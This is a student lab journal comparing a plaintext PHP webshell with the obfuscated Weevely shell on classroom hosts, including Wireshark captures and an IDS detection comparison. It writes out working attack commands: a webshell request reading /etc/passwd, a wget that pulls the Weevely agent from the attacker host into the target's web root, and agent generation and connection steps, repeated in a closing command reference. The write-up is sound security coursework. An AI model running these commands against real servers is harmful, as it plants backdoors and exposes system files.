<html>
<body>
<!--StartFragment--><html><head></head><body><h1>Class Activity 8.1 — Weevely Tech Journal</h1>
<p><strong>Student:</strong> champuser | <strong>Date:</strong> March 24, 2026 | <strong>Target:</strong> pippin (<code>10.0.5.25</code>) | <strong>Attacker:</strong> Kali (<code>10.0.17.21</code>)</p>
<hr>
<h2>Overview</h2>
<p>Compared traditional unobfuscated webshells against Weevely, an advanced obfuscated PHP web shell used for post-exploitation. The goal was to show how basic IDS/IPS systems detect plaintext webshell traffic, and how Weevely's encoding makes it significantly stealthier.</p>
<hr>
<h2>Part 1 — Traditional Webshell</h2>
<p><strong>Steps:</strong></p>
<ol>
<li>Opened Wireshark on <code>eth0</code>, set capture filter to <code>port 80</code>, started capture</li>
<li>Ran: <code>curl http://10.0.5.25/upload/charles.php?cmd=cat+/etc/passwd</code></li>
<li>Located HTTP packet → right-click → <strong>Follow → TCP Stream</strong></li>
</ol>
<p><strong>Findings:</strong></p>
<p>The TCP stream was fully readable:</p>
<ul>
<li>Command <code>cat /etc/passwd</code> was visible in the GET request</li>
<li>Full <code>/etc/passwd</code> contents visible in the response</li>
<li>Server fingerprint exposed: <code>Apache/2.4.6 (CentOS) PHP/7.3.31</code></li>
</ul>
<blockquote>
<p>Traditional webshells are easily detected by IDS/IPS — all traffic is unencrypted and human-readable on port 80.</p>
</blockquote>
<hr>
<h2>Part 2 — Weevely Setup</h2>
<h3>What is Weevely?</h3>
<p>Weevely is an advanced PHP web shell designed for post-exploitation. It obfuscates HTTP traffic so commands and responses are unreadable in network captures. It supports modules for file browsing, SQL access, network pivoting, and privilege escalation.</p>
<hr>
<h3>Step 1 — Generate the Agent</h3>
<pre><code class="language-bash">weevely generate roxi charles.php
</code></pre>
<p>Generated <code>charles.php</code> with password <code>roxi</code> — 696 bytes.</p>
<hr>
<h3>Step 2 — Upload Agent to Target</h3>
<p><strong>Challenge:</strong> FTP upload was blocked (<code>553 Could not create file</code>) — anonymous uploads were disabled in vsFTPd's config. Web upload via <code>curl -F</code> returned <code>404 Not Found</code> — no upload page existed.</p>
<p><strong>Solution:</strong> Used the existing webshell to pull the Weevely agent from Kali.</p>
<pre><code class="language-bash"># Terminal 1 — serve the file from Kali
cd ~/webshell
python3 -m http.server 8080

# Terminal 2 — use existing webshell to pull it onto pippin
curl "http://10.0.5.25/upload/charles.php?cmd=wget+http://10.0.17.21:8080/charles.php+-O+/var/www/html/upload/charles_weevely.php"

# Verify upload (blank response = success)
curl http://10.0.5.25/upload/charles_weevely.php
</code></pre>
<hr>
<h3>Step 3 — Fix Weevely Python 3.13 Compatibility</h3>
<p><strong>Challenge:</strong> <code>weevely terminal</code> crashed with <code>ModuleNotFoundError: No module named 'telnetlib'</code> — <code>telnetlib</code> was removed in Python 3.13. Error traced to <code>/usr/share/weevely/modules/backdoor/tcp.py</code> line 6.</p>
<p><strong>Solution:</strong> Wrap the import in a <code>try/except</code> block.</p>
<pre><code class="language-bash">sudo nano /usr/share/weevely/modules/backdoor/tcp.py
</code></pre>
<pre><code class="language-python"># Before
import telnetlib

# After
try:
    import telnetlib
except ImportError:
    pass
</code></pre>
<hr>
<h3>Step 4 — Connect to the Agent</h3>
<pre><code class="language-bash">weevely terminal http://10.0.5.25/upload/charles_weevely.php roxi
</code></pre>
<p>Session connected successfully:</p>
<ul>
<li><strong>Weevely version:</strong> 4.0.1</li>
<li><strong>Target:</strong> <code>10.0.5.25</code></li>
<li><strong>Session:</strong> <code>/home/champuser/.weevely/sessions/10.0.5.25/charles_weevely_0.session</code></li>
</ul>
<hr>
<h3>Step 5 — Commands Run in Session</h3>
<pre><code>weevely&gt; id
uid=48(apache) gid=48(apache) groups=48(apache)

pippin:/var/www/html/upload $ whoami
apache

pippin:/var/www/html/upload $ cat /etc/passwd
</code></pre>
<hr>
<h2>Part 3 — Weevely Wireshark Capture</h2>
<p><strong>Steps:</strong></p>
<ol>
<li>Started Wireshark on <code>eth0</code> with capture filter <code>port 80</code></li>
<li>Connected Weevely session and ran <code>cat /etc/passwd</code></li>
<li>Located HTTP POST packet → right-click → <strong>Follow → TCP Stream</strong></li>
</ol>
<p><strong>Findings:</strong></p>
<p>The TCP stream was completely obfuscated — no commands or file contents were readable:</p>
<pre><code>jBNXWkCklQHFRKAR07d48062ef2cSaUu/39uu1EpuZKbAuPd...
</code></pre>
<hr>
<h2>Comparison</h2>

Feature | Traditional Webshell | Weevely
-- | -- | --
Command visibility | Fully readable | Encoded
Response visibility | Plaintext | Encoded
IDS detection risk | Very High | Low
Traffic type | HTTP GET ?cmd= | HTTP POST with encoded body
Stealthiness | Poor | Good


<hr>
<h2>Key Takeaway</h2>
<p>A webshell that works but exposes every command in plaintext is useless against modern monitoring. Weevely demonstrates the same capability delivered in a way that blends into normal web traffic — an essential concept for red team operations. Real tools also break with OS updates; diagnosing a traceback and patching source directly is a core skill in security work.</p>
<hr>
<h2>Full Command Reference</h2>
<pre><code class="language-bash"># Traditional webshell
curl http://10.0.5.25/upload/charles.php?cmd=cat+/etc/passwd

# Generate Weevely agent
weevely generate roxi charles.php

# Serve agent from Kali
cd ~/webshell &amp;&amp; python3 -m http.server 8080

# Upload agent via existing webshell
curl "http://10.0.5.25/upload/charles.php?cmd=wget+http://10.0.17.21:8080/charles.php+-O+/var/www/html/upload/charles_weevely.php"

# Verify upload
curl http://10.0.5.25/upload/charles_weevely.php

# Fix telnetlib (Python 3.13)
sudo nano /usr/share/weevely/modules/backdoor/tcp.py

# Connect Weevely session
weevely terminal http://10.0.5.25/upload/charles_weevely.php roxi

# Commands inside session
id
whoami
cat /etc/passwd
</code></pre></body></html><!--EndFragment-->
</body>
</html>